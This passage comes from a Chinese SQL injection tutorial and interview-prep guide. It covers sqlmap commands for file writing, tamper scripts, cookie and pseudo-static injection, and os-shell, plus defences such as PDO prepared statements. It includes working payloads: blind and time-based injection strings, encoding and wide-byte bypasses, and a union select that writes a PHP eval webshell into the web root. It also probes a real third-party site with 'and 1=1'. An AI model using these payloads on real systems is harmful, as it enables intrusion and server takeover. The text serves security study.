> --file-write    本地文件   --file-dest  目标地址   -v1

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --file-write  "d:\\1.txt"   --file-dest  "C:\phpStudy\WWW\hashiqi.txt"   -v1
```

![image-20240927160705688](images/image-20240927160705688.png)

![image-20240927160639937](images/image-20240927160639937.png)

### 24，sqlmap的绕过脚本

> --tamper  “脚本名”

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 -v5 --tamper "equaltolike.py"
```

![image-20240929085202709](images/image-20240929085202709.png)

![image-20240929085240486](images/image-20240929085240486.png)

---

## **· SQL注入的防御**

### · 从网络层面防御

![image-20240929092347727](images/image-20240929092347727.png)

### · 从代码层面防御

> 手改代码，对承接的参数做一下过滤，然后再执行.....

![image-20240929092648060](images/image-20240929092648060.png)

> 使用include方式，借用别人的过滤代码进行防御
>
> 案例：凡诺

![image-20240929093245778](images/image-20240929093245778.png)

![image-20240929093431038](images/image-20240929093431038.png)

### · php代码PDO预处理参数

> 在php5.1版本之后，自带了过滤函数：prepare()
>
> 查看官网：https://www.php.cn/course/868.html

![image-20240929093900679](images/image-20240929093900679.png)

---

## **· cookie注入与伪静态注入**

### 1，cookie注入

```bash
python2 sqlmap.py -r d:\1.txt --level 3
```

### 2，伪静态注入

```bash
#伪静态的含义：有时候，企业为了节约流量成本，增加企业官网的被浏览效率；
	- 将动态代码，通过web中间件，伪造成“静态资源”，让浏览器缓存；
	- /sql/sql.php/id/1.html ... [nginx]  ...  /sql/sql.php?id=1   
	
#案例：老男孩官网的伪静态	
https://www.oldboyedu.com/zuixin_wenzhang/index/id/523
```

![image-20240929094929980](images/image-20240929094929980.png)

```bash
https://www.oldboyedu.com/zuixin_wenzhang/index?id=523

https://www.oldboyedu.com/zuixin_wenzhang/index?id=523 and 1=1
.....
```

![image-20240929095243022](images/image-20240929095243022.png)

### 3，sqlmap跑伪静态

```bash
#如果你猜测一个链接是伪静态：
	- http://www.xxx.com/sql/index/id/3-6.html

#你可以将文件名改成*的方式交给sqlmap进行注入检测
python2 sqlmap.py -u http://www.xxx.com/sql/index/id/3*.html -v5 --level 3 
```

---

## **· SQL注入常见面试题**

### · 基础面试题

> mysql注入点，用工具进行一句话木马注入，需要哪些前提条件？？？？？？？

```bash
#1,需要知道你的代码目录的路径；
#2,root管理员权限
#3,secure_file_priv=""  #为空
```

> 我要注入目标网站，知道对方有数据库mysql，为什么目标网站的服务器端口，只能扫描出80？？？？？？？？

```bash
1, 3306不对外开放；
2，数据库改端口；
3，网站和数据库，不在一台机器上。
```

> 如果网站注入时，我的字符被转移了，我们怎么突破过去？？

```bash
1,使用编码的方式绕过、突破（URL、16进制的）
	'  == %2527
2,宽字节%df，实际上就是使用一个编码汉字等字符，占用这个它识别的位置，占用过滤的位置；
```

![image-20240929104121039](images/image-20240929104121039.png)

> sql注入有几种类型？？？

```bash
1, 报错注入
2，布尔注入
3，延时注入（盲注）
4，union注入
5，堆叠注入【；】
6，宽字节；
```

> 报错注入的函数？？？？？？

```bash
updatexml()   函数
	· insert
	· update
	· delete
extractvalue()
```

> 如何判断延时注入？？？？

```bash
1,基于布尔型盲注
	xxx' and ascii(substr(database(),1,1))=112 #
2,基于时间型盲注
	xxx' and sleep(5)
	WAIT DELAY '0:0:5'--
3,基于报错盲注......
```

> 盲注和延时注入共同点是啥？？？？

```bash
#都是一个一个猜，一个一个破解；
```

> 注入时，可以不使用and、or、xor等等，直接使用order by 开始注入吗？？？？

```bash
#and、or、xor是用来判断是否存在注入点的，如果知道有注入点了，就不需要再执行测试了。
当然可以...
```

> 如果get和post都被防御了，还可以采用什么方式注入？？？？？？

```bash
#还可以cookie注入的方式
```

### · 业务经验面试题

> SQL注入漏洞只能查账号和密码吗？？？？？？？

```bash
#1,mssql(sqlserver)
	· public权限（最低权限）：就可以获取账号和密码；
	· dbowner权限：获取webshell；控制系统，上传一句话木马.....
	· sa权限：直接可以借助xp_cmdshell控制系统；为所欲为....
#2，mysql：
	· 前提条件：root权限、代码目录、mysql.ini配置文件：secure_file_priv="" 设置为空
	· 就可以获取webshell、上传一句话木马、.....
```

> 如果提交的信息参数，不是提交给数据库，而是提交给代码脚本（xxx.jsp或者xxx.php）那么如何获取shell？？？

```bash
#直接往里写一句话木马。然后浏览器访问这个文件，就获取了；
```

> 如果发现xxx.php?uid=110是注入点，你有几种方法和思路获取webshell？？？？？哪种更好？

```bash
#1,union注入，直接创建写入文件一句话木马
xxx.php?uid=110 ' union select "<?php @eval($_POST['123']);?>",2 into outfile "C:\\phpStudy\\WWW\\123.php"+--+&Submit=Submit

#2，sqlmap：
	· --os-shell 获取一个shell，通过联合查询找到管理员的账号和密码；
	· 扫描目标网站的管理员登录页面（御剑、bp、..工具）登录后台，上传一句话木马，进而控制其系统.....
```

